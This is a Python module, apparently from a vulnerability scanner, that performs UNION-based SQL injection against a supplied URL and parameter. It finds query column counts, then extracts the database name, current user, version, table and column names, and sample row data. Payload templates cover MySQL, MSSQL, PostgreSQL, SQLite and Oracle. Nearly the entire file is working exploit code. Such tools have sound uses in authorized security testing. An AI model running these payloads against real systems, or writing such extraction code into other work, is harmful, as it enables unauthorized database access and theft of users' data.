"""
SQLi utility module.
Contains helper functions for SQL injection scanning and data extraction.
"""

import asyncio
import logging
import re
from typing import Any, Dict, List, Optional, Set, Tuple, Union

import httpx

from src.utils.http_utils import get_headers

from .detectors.types import DatabaseType, SQLiTechnique

logger = logging.getLogger(__name__)


async def determine_column_count(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    method: str,
    json_mode: bool,
    session_manager=None,
) -> Optional[int]:
    """
    Determine the number of columns in a query result using UNION-based techniques.

    Args:
        client: HTTPX client for making requests
        url: Target URL
        param: Parameter name
        method: HTTP method
        json_mode: Whether to use JSON data
        session_manager: Optional session manager

    Returns:
        Number of columns if determined, None otherwise
    """
    # Try to identify column count using ORDER BY
    max_columns_to_try = 20
    baseline_response = None

    try:
        # Get baseline response for comparison
        headers = get_headers(session_manager=session_manager)
        if method.upper() == "GET":
            params = {param: "1'"}
            baseline_response = await client.get(url, params=params, headers=headers)
        else:
            if json_mode:
                json_data = {param: "1'"}
                baseline_response = await client.post(
                    url, json=json_data, headers=headers
                )
            else:
                data = {param: "1'"}
                baseline_response = await client.post(url, data=data, headers=headers)

        baseline_content = baseline_response.text
        baseline_status = baseline_response.status_code
    except Exception as e:
        logger.debug(f"Error getting baseline response: {e}")
        return None

    # First try ORDER BY approach which is less intrusive
    for col_num in range(1, max_columns_to_try + 1):
        try:
            payload = f"' ORDER BY {col_num}--"

            headers = get_headers(session_manager=session_manager)
            if method.upper() == "GET":
                params = {param: payload}
                response = await client.get(url, params=params, headers=headers)
            else:
                if json_mode:
                    json_data = {param: payload}
                    response = await client.post(url, json=json_data, headers=headers)
                else:
                    data = {param: payload}
                    response = await client.post(url, data=data, headers=headers)

            # If response is significantly different from the next ORDER BY, we found our limit
            if col_num > 1 and (
                abs(len(response.text) - len(baseline_content)) > 100
                or response.status_code != baseline_status
            ):
                logger.debug(
                    f"Column count determined to be {col_num - 1} using ORDER BY"
                )
                return col_num - 1

        except Exception as e:
            logger.debug(f"Error during ORDER BY column detection: {e}")
            break

    # Fallback to UNION SELECT NULL approach
    for col_num in range(1, max_columns_to_try + 1):
        null_list = ",".join(["NULL"] * col_num)
        payload = f"' UNION SELECT {null_list}--"

        try:
            headers = get_headers(session_manager=session_manager)
            if method.upper() == "GET":
                params = {param: payload}
                response = await client.get(url, params=params, headers=headers)
            else:
                if json_mode:
                    json_data = {param: payload}
                    response = await client.post(url, json=json_data, headers=headers)
                else:
                    data = {param: payload}
                    response = await client.post(url, data=data, headers=headers)

            # If we don't see a "UNION SELECT" related error but there's a change in response, likely success
            if (
                all(
                    x not in response.text.lower()
                    for x in ["union", "select", "syntax", "error"]
                )
                and response.status_code == baseline_status
                and abs(len(response.text) - len(baseline_content)) < 500
            ):
                logger.debug(
                    f"Column count determined to be {col_num} using UNION SELECT"
                )
                return col_num

        except Exception as e:
            logger.debug(f"Error during UNION column detection: {e}")
            continue

    # If all attempts fail, return None
    return None


async def extract_basic_info(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    method: str,
    json_mode: bool,
    extraction_queries: Dict,
    result: Dict[str, Any],
    session_manager=None,
) -> None:
    """
    Extract basic database information such as name, user, and version.

    Args:
        client: HTTPX client for making requests
        url: Target URL
        param: Parameter name
        method: HTTP method
        json_mode: Whether to use JSON data
        extraction_queries: Dictionary containing extraction queries
        result: Result dictionary to update
        session_manager: Optional session manager
    """
    fields_to_extract = ["database_name", "current_user", "version"]

    for field in fields_to_extract:
        if field not in extraction_queries:
            continue

        query_info = extraction_queries[field]

        # Handle both single query and multiple query fallbacks
        if isinstance(query_info, list):
            queries = query_info
        else:
            queries = [query_info]

        for query_tuple in queries:
            payload, pattern = query_tuple

            try:
                headers = get_headers(session_manager=session_manager)
                if method.upper() == "GET":
                    params = {param: payload}
                    response = await client.get(url, params=params, headers=headers)
                else:
                    if json_mode:
                        json_data = {param: payload}
                        response = await client.post(
                            url, json=json_data, headers=headers
                        )
                    else:
                        data = {param: payload}
                        response = await client.post(url, data=data, headers=headers)

                # Look for matches in response
                match = re.search(pattern, response.text, re.IGNORECASE)
                if match:
                    result[field] = match.group(1)
                    result["evidence"].append(f"Extracted {field}: {result[field]}")
                    logger.debug(f"Found {field}: {result[field]}")
                    break

            except Exception as e:
                logger.debug(f"Error extracting {field}: {e}")
                continue


async def extract_tables(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    method: str,
    json_mode: bool,
    extraction_queries: Dict,
    result: Dict[str, Any],
    session_manager=None,
) -> None:
    """
    Extract database table names.

    Args:
        client: HTTPX client for making requests
        url: Target URL
        param: Parameter name
        method: HTTP method
        json_mode: Whether to use JSON data
        extraction_queries: Dictionary containing extraction queries
        result: Result dictionary to update
        session_manager: Optional session manager
    """
    if "tables" not in extraction_queries:
        return

    # Extract up to 10 tables to avoid excessive requests
    for offset in range(10):
        try:
            payload, pattern = extraction_queries["tables"]
            formatted_payload = payload.format(offset=offset)

            headers = get_headers(session_manager=session_manager)
            if method.upper() == "GET":
                params = {param: formatted_payload}
                response = await client.get(url, params=params, headers=headers)
            else:
                if json_mode:
                    json_data = {param: formatted_payload}
                    response = await client.post(url, json=json_data, headers=headers)
                else:
                    data = {param: formatted_payload}
                    response = await client.post(url, data=data, headers=headers)

            # Look for table name match
            match = re.search(pattern, response.text, re.IGNORECASE)
            if match:
                table_name = match.group(1)
                if table_name not in result["tables"]:
                    result["tables"].append(table_name)
                    logger.debug(f"Found table: {table_name}")
            else:
                # No more tables to extract
                break

        except Exception as e:
            logger.debug(f"Error extracting table at offset {offset}: {e}")
            break

    if result["tables"]:
        result["evidence"].append(
            f"Found {len(result['tables'])} tables: {', '.join(result['tables'][:5])}{' and more...' if len(result['tables']) > 5 else ''}"
        )


async def extract_columns(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    method: str,
    json_mode: bool,
    extraction_queries: Dict,
    result: Dict[str, Any],
    session_manager=None,
) -> None:
    """
    Extract columns for each discovered table.

    Args:
        client: HTTPX client for making requests
        url: Target URL
        param: Parameter name
        method: HTTP method
        json_mode: Whether to use JSON data
        extraction_queries: Dictionary containing extraction queries
        result: Result dictionary to update
        session_manager: Optional session manager
    """
    if not result["tables"] or "columns" not in extraction_queries:
        return

    # Extract columns for up to 5 tables to avoid excessive requests
    for table in result["tables"][:5]:
        result["columns"][table] = []

        # Extract up to 10 columns per table
        for offset in range(10):
            try:
                payload, pattern = extraction_queries["columns"]
                formatted_payload = payload.format(table=table, offset=offset)

                headers = get_headers(session_manager=session_manager)
                if method.upper() == "GET":
                    params = {param: formatted_payload}
                    response = await client.get(url, params=params, headers=headers)
                else:
                    if json_mode:
                        json_data = {param: formatted_payload}
                        response = await client.post(
                            url, json=json_data, headers=headers
                        )
                    else:
                        data = {param: formatted_payload}
                        response = await client.post(url, data=data, headers=headers)

                # Look for column name match
                match = re.search(pattern, response.text, re.IGNORECASE)
                if match:
                    column_name = match.group(1)
                    if column_name not in result["columns"][table]:
                        result["columns"][table].append(column_name)
                        logger.debug(f"Found column {column_name} in table {table}")
                else:
                    # No more columns to extract for this table
                    break

            except Exception as e:
                logger.debug(
                    f"Error extracting column at offset {offset} for table {table}: {e}"
                )
                break

        if result["columns"][table]:
            result["evidence"].append(
                f"Table {table} has columns: {', '.join(result['columns'][table][:5])}{' and more...' if len(result['columns'][table]) > 5 else ''}"
            )


async def extract_sample_data(
    client: httpx.AsyncClient,
    url: str,
    param: str,
    method: str,
    json_mode: bool,
    columns_count: int,
    result: Dict[str, Any],
    session_manager=None,
) -> None:
    """
    Extract sample data for discovered tables and columns.

    Args:
        client: HTTPX client for making requests
        url: Target URL
        param: Parameter name
        method: HTTP method
        json_mode: Whether to use JSON data
        columns_count: Number of columns in the query result
        result: Result dictionary to update
        session_manager: Optional session manager
    """
    # Only extract data if we have tables and columns
    if not result["tables"] or not result["columns"]:
        return

    # Extract data for up to 3 tables to avoid excessive requests
    for table in list(result["columns"].keys())[:3]:
        if not result["columns"][table]:
            continue

        result["sample_data"][table] = {}

        # Extract data for up to 5 columns per table
        for column in result["columns"][table][:5]:
            result["sample_data"][table][column] = []

            # Extract up to 3 sample rows
            for offset in range(3):
                try:
                    # Create a UNION query that selects the specific column from the table
                    payload = f"' UNION SELECT {column}," + ",".join(
                        ["NULL"] * (columns_count - 1)
                    )
                    payload += f" FROM {table} LIMIT 1 OFFSET {offset}--"

                    headers = get_headers(session_manager=session_manager)
                    if method.upper() == "GET":
                        params = {param: payload}
                        response = await client.get(url, params=params, headers=headers)
                    else:
                        if json_mode:
                            json_data = {param: payload}
                            response = await client.post(
                                url, json=json_data, headers=headers
                            )
                        else:
                            data = {param: payload}
                            response = await client.post(
                                url, data=data, headers=headers
                            )

                    # Extract data from response (look for typical patterns)
                    # This is a simplified approach - in reality, we'd need more sophisticated parsing
                    # based on the specific database output format
                    patterns = [
                        # Look for data in HTML tables
                        r"<td[^>]*>(.*?)</td>",
                        # Look for JSON-like output
                        r"\"[\w_]+\"\s*:\s*\"([^\"]+)\"",
                        # Look for plaintext
                        r"\b([\w@.\s-]+)\b",
                    ]

                    for pattern in patterns:
                        matches = re.findall(pattern, response.text)
                        if matches:
                            for match in matches:
                                if (
                                    match.strip()
                                    and not match.strip().isdigit()
                                    and len(match.strip()) > 2
                                ):
                                    result["sample_data"][table][column].append(
                                        match.strip()
                                    )
                                    break

                    if not result["sample_data"][table][column]:
                        # No more data to extract for this column
                        break

                except Exception as e:
                    logger.debug(
                        f"Error extracting data at offset {offset} for table {table}, column {column}: {e}"
                    )
                    break

            if result["sample_data"][table][column]:
                result["evidence"].append(
                    f"Sample data for {table}.{column}: {', '.join(result['sample_data'][table][column])}"
                )


def merge_extraction_results(target: Dict[str, Any], source: Dict[str, Any]) -> None:
    """
    Merge extraction results from one method into the main results.

    Args:
        target: Target results dictionary to update
        source: Source results dictionary with new data
    """
    target["success"] = source["success"]

    # Copy basic fields if present in source
    for field in ["database_name", "current_user", "version"]:
        if source.get(field):
            target[field] = source[field]

    # Merge tables
    if source.get("tables"):
        target["tables"].extend(
            [table for table in source["tables"] if table not in target["tables"]]
        )

    # Merge columns
    for table, columns in source.get("columns", {}).items():
        if table not in target["columns"]:
            target["columns"][table] = []
        target["columns"][table].extend(
            [col for col in columns if col not in target["columns"].get(table, [])]
        )

    # Merge sample data
    for table, data in source.get("sample_data", {}).items():
        if table not in target["sample_data"]:
            target["sample_data"][table] = data
        else:
            # For each column in this table's sample data, merge rows
            for col, rows in data.items():
                if col not in target["sample_data"][table]:
                    target["sample_data"][table][col] = rows
                else:
                    target["sample_data"][table][col].extend(
                        [
                            row
                            for row in rows
                            if row not in target["sample_data"][table][col]
                        ]
                    )

    # Merge evidence and limit length
    if source.get("evidence"):
        target["evidence"].extend(source["evidence"])
        if len(target["evidence"]) > 20:  # Limit evidence to reasonable amount
            target["evidence"] = target["evidence"][:20]


def generate_extraction_queries(
    columns_count: int, db_type: Optional[DatabaseType] = None
) -> Dict:
    """
    Generate extraction queries for the specified database type and column count.

    Args:
        columns_count: Number of columns in the query result
        db_type: Database type if known

    Returns:
        Dictionary with extraction queries
    """
    if not db_type or db_type == DatabaseType.MYSQL:
        return {
            "database_name": (
                f"' UNION SELECT database(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\w\d_-]+)",
            ),
            "current_user": (
                f"' UNION SELECT user(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\w\d_@-]+)",
            ),
            "version": (
                f"' UNION SELECT version(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\d\.]+)",
            ),
            "tables": (
                f"' UNION SELECT table_name,{','.join(['NULL'] * (columns_count-1))} FROM information_schema.tables WHERE table_schema=database() LIMIT 1 OFFSET {{offset}}--",
                r"([\w\d_]+)",
            ),
            "columns": (
                f"' UNION SELECT column_name,{','.join(['NULL'] * (columns_count-1))} FROM information_schema.columns WHERE table_name='{{table}}' LIMIT 1 OFFSET {{offset}}--",
                r"([\w\d_]+)",
            ),
        }
    elif db_type == DatabaseType.MSSQL:
        return {
            "database_name": (
                f"' UNION SELECT DB_NAME(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\w\d_-]+)",
            ),
            "current_user": (
                f"' UNION SELECT USER_NAME(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\w\d_@-]+)",
            ),
            "version": (
                f"' UNION SELECT @@version,{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"Microsoft SQL Server ([\d]+)",
            ),
            "tables": (
                f"' UNION SELECT name,{','.join(['NULL'] * (columns_count-1))} FROM sysobjects WHERE xtype='U' ORDER BY name OFFSET {{offset}} ROWS FETCH NEXT 1 ROWS ONLY--",
                r"([\w\d_]+)",
            ),
            "columns": (
                f"' UNION SELECT name,{','.join(['NULL'] * (columns_count-1))} FROM syscolumns WHERE id=OBJECT_ID('{{table}}') ORDER BY name OFFSET {{offset}} ROWS FETCH NEXT 1 ROWS ONLY--",
                r"([\w\d_]+)",
            ),
        }
    elif db_type == DatabaseType.POSTGRES:
        return {
            "database_name": (
                f"' UNION SELECT current_database(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\w\d_-]+)",
            ),
            "current_user": (
                f"' UNION SELECT current_user,{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\w\d_@-]+)",
            ),
            "version": (
                f"' UNION SELECT version(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"PostgreSQL ([\d\.]+)",
            ),
            "tables": (
                f"' UNION SELECT tablename,{','.join(['NULL'] * (columns_count-1))} FROM pg_tables WHERE schemaname = 'public' LIMIT 1 OFFSET {{offset}}--",
                r"([\w\d_]+)",
            ),
            "columns": (
                f"' UNION SELECT column_name,{','.join(['NULL'] * (columns_count-1))} FROM information_schema.columns WHERE table_name='{{table}}' LIMIT 1 OFFSET {{offset}}--",
                r"([\w\d_]+)",
            ),
        }
    elif db_type == DatabaseType.SQLITE:
        return {
            "database_name": (
                f"' UNION SELECT 'main',{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"(main)",
            ),
            "current_user": (
                f"' UNION SELECT 'sqlite',{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"(sqlite)",
            ),
            "version": (
                f"' UNION SELECT sqlite_version(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                r"([\d\.]+)",
            ),
            "tables": (
                f"' UNION SELECT name,{','.join(['NULL'] * (columns_count-1))} FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET {{offset}}--",
                r"([\w\d_]+)",
            ),
            "columns": (
                f"' UNION SELECT sql,{','.join(['NULL'] * (columns_count-1))} FROM sqlite_master WHERE tbl_name='{{table}}' AND type='table'--",
                r"([\w\d_]+)",
            ),
        }
    elif db_type == DatabaseType.ORACLE:
        return {
            "database_name": (
                f"' UNION SELECT SYS_CONTEXT('USERENV','DB_NAME'),{','.join(['NULL'] * (columns_count-1))} FROM DUAL--",
                r"([\w\d_-]+)",
            ),
            "current_user": (
                f"' UNION SELECT USER,{','.join(['NULL'] * (columns_count-1))} FROM DUAL--",
                r"([\w\d_@-]+)",
            ),
            "version": (
                f"' UNION SELECT banner,{','.join(['NULL'] * (columns_count-1))} FROM v$version WHERE rownum=1--",
                r"Production ([\d\.]+)",
            ),
            "tables": (
                f"' UNION SELECT table_name,{','.join(['NULL'] * (columns_count-1))} FROM all_tables WHERE rownum=1 AND rownum<={{offset+1}} MINUS SELECT table_name,{','.join(['NULL'] * (columns_count-1))} FROM all_tables WHERE rownum<={{offset}}--",
                r"([\w\d_]+)",
            ),
            "columns": (
                f"' UNION SELECT column_name,{','.join(['NULL'] * (columns_count-1))} FROM all_tab_columns WHERE table_name='{{table}}' AND rownum=1 AND rownum<={{offset+1}} MINUS SELECT column_name,{','.join(['NULL'] * (columns_count-1))} FROM all_tab_columns WHERE table_name='{{table}}' AND rownum<={{offset}}--",
                r"([\w\d_]+)",
            ),
        }
    else:
        # Generic fallbacks for unknown DB type
        return {
            "database_name": [
                (
                    f"' UNION SELECT database(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                    r"([\w\d_-]+)",
                ),
                (
                    f"' UNION SELECT DB_NAME(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                    r"([\w\d_-]+)",
                ),
                (
                    f"' UNION SELECT current_database(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                    r"([\w\d_-]+)",
                ),
            ],
            "current_user": [
                (
                    f"' UNION SELECT user(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                    r"([\w\d_@-]+)",
                ),
                (
                    f"' UNION SELECT USER_NAME(),{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                    r"([\w\d_@-]+)",
                ),
                (
                    f"' UNION SELECT current_user,{','.join(['NULL'] * (columns_count-1))} WHERE 1=0--",
                    r"([\w\d_@-]+)",
                ),
                (
                    f"' UNION SELECT USER,{','.join(['NULL'] * (columns_count-1))} FROM DUAL--",
                    r"([\w\d_@-]+)",
                ),
            ],
        }
